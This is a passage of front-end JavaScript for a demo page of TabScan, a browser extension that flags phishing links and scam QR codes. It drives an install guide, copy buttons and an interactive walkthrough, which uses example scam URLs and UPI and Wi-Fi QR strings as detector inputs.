      const info = BROWSER_GUIDES[key] || BROWSER_GUIDES.chrome;
      document.querySelectorAll("[data-browser-card]").forEach((card) => {
        card.classList.toggle("is-selected", card.dataset.browserCard === key);
      });
      $("guide-browser-tag").textContent = `GUIDED INSTALL \u2022 ${info.name.toUpperCase()}`;
      $("guide-browser-title").textContent = `Installing TabScan in ${info.name}`;
      $("guide-ext-url").textContent = info.url;
      $("guide-dev-note").textContent = info.devNote;
      const copyBtn = $("guide-copy-btn");
      if (copyBtn) {
        copyBtn.dataset.copyUrl = info.url;
        copyBtn.querySelector("span").textContent = `Copy ${info.url}`;
      }
    }

    document.querySelectorAll("[data-browser-select]").forEach((btn) => {
      btn.addEventListener("click", () => {
        selectBrowser(btn.dataset.browserSelect);
        guideBox.scrollIntoView({ behavior: "smooth", block: "nearest" });
      });
    });

    document.querySelectorAll("[data-copy-url], #guide-copy-btn").forEach((btn) => {
      btn.addEventListener("click", async () => {
        const url = btn.dataset.copyUrl || $("guide-ext-url")?.textContent || "chrome://extensions";
        const labelSpan = btn.querySelector("span");
        const prev = labelSpan ? labelSpan.textContent : btn.textContent;
        try {
          await navigator.clipboard.writeText(url);
          if (labelSpan) labelSpan.textContent = `Copied ${url}!`;
          else btn.textContent = "Copied!";
        } catch {
          if (labelSpan) labelSpan.textContent = url;
          else btn.textContent = url;
        }
        window.setTimeout(() => {
          if (labelSpan) labelSpan.textContent = prev;
          else btn.textContent = prev;
        }, 1600);
      });
    });

    selectBrowser("chrome");
  }

  /* ==========================================================================
     3B. INTERACTIVE "HOW DOES IT WORK EXACTLY?" WALKTHROUGH
     ========================================================================== */
  const WALK_SCENARIOS = {
    bank: {
      verdictClass: "dangerous",
      verdictText: "RESULT: UNSAFE (1/100)",
      scenario: 'Example: Button says "PayPal Security" but links to https://paypa1-account-verify.top/login',
      preset: "paypal-spoof",
      steps: [
        ["STEP 01 \u2022 SPOTS IT", "Watches link & text", "Reads the button text ('PayPal') and the real web address behind it as you browse.", "Anchor mismatch flagged"],
        ["STEP 02 \u2022 UNWRAPS IT", "Follows any redirects", "Checks if the link bounces through a shortener or sketchy redirect before opening.", "Direct .top host checked"],
        ["STEP 03 \u2022 SCORES CLUES", "Checks 25+ scam signals", "Spots 'paypa1' (number 1 instead of l), a high-risk .top ending, and login bait words.", "99% scam probability"],
        ["STEP 04 \u2022 PROTECTS YOU", "Shows red alert & learns", "Pops up a compact warning card with simple words—and remembers this scam pattern.", "Saved to scam memory"],
      ],
    },
    upi: {
      verdictClass: "caution",
      verdictText: "RESULT: WARNING (UPI TRAP)",
      scenario: 'Example: QR code reads upi://pay?pa=refund-support@ybl&pn=Instant%20Cashback&am=4999',
      preset: "upi-scam",
      steps: [
        ["STEP 01 \u2022 DECODES QR", "Reads payment QR matrix", "Automatically extracts the hidden upi:// payment link from the image on screen.", "UPI payment detected"],
        ["STEP 02 \u2022 READS FIELDS", "Pulls out receiver & amount", "Unpacks who receives the money ('Instant Cashback'), VPA ID, and exact amount (4999 INR).", "Fields surfaced clearly"],
        ["STEP 03 \u2022 SPOTS TRAP", "Checks cashback/prize bait", "Flags 'Cashback' and 'Claim Prize' wording—receiving money never requires approving a pay QR.", "Payment lure detected"],
        ["STEP 04 \u2022 WARNS YOU", "Explains in simple words", "Shows the exact receiver and amount on screen so you don't accidentally send money.", "Plain-English summary"],
      ],
    },
    wifi: {
      verdictClass: "caution",
      verdictText: "RESULT: SUSPICIOUS WI-FI",
      scenario: 'Example: QR sticker reads WIFI:T:nopass;S:Airport_Free_WiFi;;',
      preset: "wifi-open",
      steps: [
        ["STEP 01 \u2022 DECODES QR", "Reads Wi-Fi config QR", "Decodes the WIFI: string automatically from a webpage image or printed photo.", "Wi-Fi payload parsed"],
        ["STEP 02 \u2022 READS SETTINGS", "Extracts network & security", "Checks network name ('Airport_Free_WiFi') and encryption type ('Open / Unencrypted').", "Encryption: NONE"],
        ["STEP 03 \u2022 CHECKS RISK", "Flags open hotspot risk", "Unencrypted Wi-Fi lets nearby strangers snoop on traffic or set up fake 'evil-twin' hotspots.", "Public trap flagged"],
        ["STEP 04 \u2022 ADVISES YOU", "Caution card shown", "Warns you clearly before your device joins an unencrypted network automatically.", "Logged to local vault"],
      ],
    },
    camera: {
      verdictClass: "safe",
      verdictText: "WORKS ON CAMERA & PHOTOS",
      scenario: "Example: Pointing your webcam at a cafe menu, event poster, or uploading a dark-mode QR screenshot",
      tab: "camera",
      steps: [
        ["STEP 01 \u2022 CAPTURES FRAME", "Webcam or photo upload", "Click 'Camera QR' in TabScan or upload any screenshot—even inverted white-on-black QRs.", "16px quiet-zone added"],
        ["STEP 02 \u2022 DUAL DECODE", "Reads tricky QR prints", "Uses built-in BarcodeDetector plus jsQR fallback locally inside your browser.", "Decoded 100% locally"],
        ["STEP 03 \u2022 FULL CHECK", "Runs all 25+ safety clues", "Checks final destination, brand spoofing, malware feeds, and past scam fingerprints.", "Trust score 0\u2013100"],
        ["STEP 04 \u2022 ONE-CLICK OPEN", "Open safely when ready", "Displays what the QR opens in plain English with an Open button and safety prompt if risky.", "Saved to 500 MB log"],
      ],
    },
    safe: {
      verdictClass: "safe",
      verdictText: "RESULT: SAFE (99/100)",
      scenario: "Example: Visiting or scanning https://www.google.com/ during everyday browsing",
      preset: "safe-google",
      steps: [
        ["STEP 01 \u2022 SPOTS IT", "Watches quietly", "Checks the visible link or QR code automatically in the background.", "URL parsed cleanly"],
        ["STEP 02 \u2022 VERIFIES TRUST", "Confirms HTTPS & domain", "Verifies clean HTTPS, authentic domain, and zero deceptive tricks.", "Verified domain match"],
        ["STEP 03 \u2022 STAYS SILENT", "Zero distracting popups", "Because the score is Safe (76\u2013100), TabScan shows nothing on your webpage.", "0 screen interruptions"],
        ["STEP 04 \u2022 LOGS & LEARNS", "Saved quietly in popup", "Records the safe visit in your 500 MB local history and strengthens safe learning baselines.", "Baseline updated"],
      ],
    },
  };

  function initWalkthrough() {
    const grid = $("walk-steps-grid");
    if (!grid) return;

    const pill = $("walk-verdict-pill");
    const scenarioText = $("walk-scenario-text");
    const tryLink = $("walk-try-link");
    const tabs = Array.from(document.querySelectorAll(".walk-tab-btn[data-walk-key]"));
    let activeKey = "bank";

    function renderWalk(key) {
      const data = WALK_SCENARIOS[key] || WALK_SCENARIOS.bank;
      activeKey = key;
      tabs.forEach((btn) => btn.classList.toggle("is-active", btn.dataset.walkKey === key));

      if (pill) {
        pill.className = `verdict-pill ${data.verdictClass}`;
        pill.textContent = data.verdictText;
      }
      if (scenarioText) scenarioText.textContent = data.scenario;

      grid.innerHTML = data.steps
        .map(
          ([num, title, desc, out]) => `
            <article class="walk-step-card">
              <div>
                <div class="walk-step-num">${escapeHtml(num)}</div>
                <h4>${escapeHtml(title)}</h4>
                <p style="margin-top:8px;">${escapeHtml(desc)}</p>
              </div>
              <div class="walk-step-out">${escapeHtml(out)}</div>
            </article>
          `,
        )
        .join("");
    }

    tabs.forEach((btn) => {
      btn.addEventListener("click", () => renderWalk(btn.dataset.walkKey));
    });

    tryLink?.addEventListener("click", (e) => {
      const data = WALK_SCENARIOS[activeKey];
      if (!data) return;
      e.preventDefault();
      if (data.tab) {
        switchTestbenchTab(data.tab);
      } else if (data.preset && PRESETS[data.preset]) {
        const p = PRESETS[data.preset];
        switchTestbenchTab("analyzer");
        setSandboxMode(p.mode);
        if ($("tb-payload-input")) $("tb-payload-input").value = p.payload;
        if ($("tb-anchor-input")) $("tb-anchor-input").value = p.anchor || "";
        runTestbenchAnalysis();
      }
      $("testbench")?.scrollIntoView({ behavior: "smooth" });
    });

    renderWalk("bank");
  }

  document.addEventListener("DOMContentLoaded", () => {
    initGlobalChrome();
    initHeroCircularWheel();
    initWalkthrough();
    initStickyFeatures();
    initTechDial();
    initTestbench();
    initDownloadsPage();
  });
})();
